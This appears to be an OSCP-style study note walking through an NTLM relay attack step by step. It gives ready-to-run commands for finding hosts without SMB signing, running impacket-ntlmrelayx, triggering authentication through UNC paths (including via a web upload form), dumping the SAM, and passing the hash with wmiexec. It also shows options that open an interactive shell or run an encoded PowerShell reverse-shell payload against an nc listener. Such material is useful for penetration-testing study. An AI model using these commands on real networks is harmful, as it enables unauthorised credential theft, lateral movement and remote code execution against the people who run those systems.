# NTLM Relay

## The idea

A host authenticates to you with a **NetNTLM** challenge/response. Instead of cracking it, you forward it live to another machine: the target sees a normal login and accepts it.

```text
Need:  an authentication to relay  +  a target that accepts it
Get:   that account's rights on the target, for the duration of the connection
```

> The trigger is the hard part. The approved way is a **manual connection** from a host you already control: no poisoning, no spoofing.

## Step 1 — Find targets

SMB signing must **not be required** on the target, otherwise the relay fails silently.

```shell
nxc smb <range> -u '' -p '' --gen-relay-list targets.txt
cat targets.txt
```

> Only hosts without required signing, one IP per line. Empty file = no target, stop here. Domain Controllers require signing, so they never appear: relay to member servers.

## Step 2 — Start the relay

```shell
impacket-ntlmrelayx -tf targets.txt -smb2support
```

> A **listener**, not a one-shot command. Keep it open in its own terminal. When an authentication arrives it prints the target, the user and the result; if the account is local admin there, it dumps the SAM automatically.

## Step 3 — Trigger the authentication

On the host you already control:

```cmd
dir \\<your-ip>\share
```

```powershell
ls \\<your-ip>\share
```

> The share does not need to exist: the connection attempt is enough. The account running the command is the one whose rights you inherit on the target.

```text
# web app with an upload form that resolves a UNC path server-side
\\<your-ip>\share\nonexistent.txt
```

> The web server authenticates with its service account.

> **Order matters**: relay first, trigger second. If the trigger runs before the listener, the authentication is lost.

## What you get

```text
Account is local admin on the target   → SAM dump in the console
Account is a normal user               → no dump, look for a host where it has more rights
```

```shell
impacket-wmiexec -hashes :<hash> ./administrator@<target>
```

> The relayed authentication lasts only for the connection. What you keep is the SAM dump: the local admin hash, for pass-the-hash.

### Other actions

```shell
impacket-ntlmrelayx -tf targets.txt -smb2support -i
```

> `-i` opens an interactive SMB shell on the target when the relay succeeds.

```shell
impacket-ntlmrelayx -tf targets.txt -smb2support -c "powershell -e <base64>"
```

> `-c` runs a command on the target. Start your listener before the relay.

```shell
impacket-ntlmrelayx --no-http-server -smb2support -t <target> -c "powershell -enc <base64>"
```

> Single target, HTTP listener disabled: fewer moving parts.

> The base64 for `-enc` must be **UTF-16LE**, otherwise PowerShell fails to decode it:
>
> ```powershell
> $Bytes = [System.Text.Encoding]::Unicode.GetBytes('<payload>')
> [Convert]::ToBase64String($Bytes)
> ```
>
> Start your listener (`nc -nvlp <port>`) before the relay, and use the same port in the payload.

## Common mistakes

```text
Target requires signing                → silent failure
Trigger before the relay is listening  → authentication lost
Relaying back to the victim itself     → blocked by Windows (loopback)
Wrong IP in the UNC path               → no authentication arrives
Using the NetNTLMv2 hash for PtH       → it must be cracked first
```

## Next

| Finding | Go to |
| --- | --- |
| SAM dump | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash\|Pass the Hash]] |
| Interactive shell | enumerate, then dump LSASS |
| Relayed as a normal user | find a host where the account has more rights |
| Want to crack instead | [[Responder\|Responder]] — capture and `hashcat -m 5600` |

## Related

- [[ntlmrelayx|ntlmrelayx]]
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/SMB|SMB]] — section 8
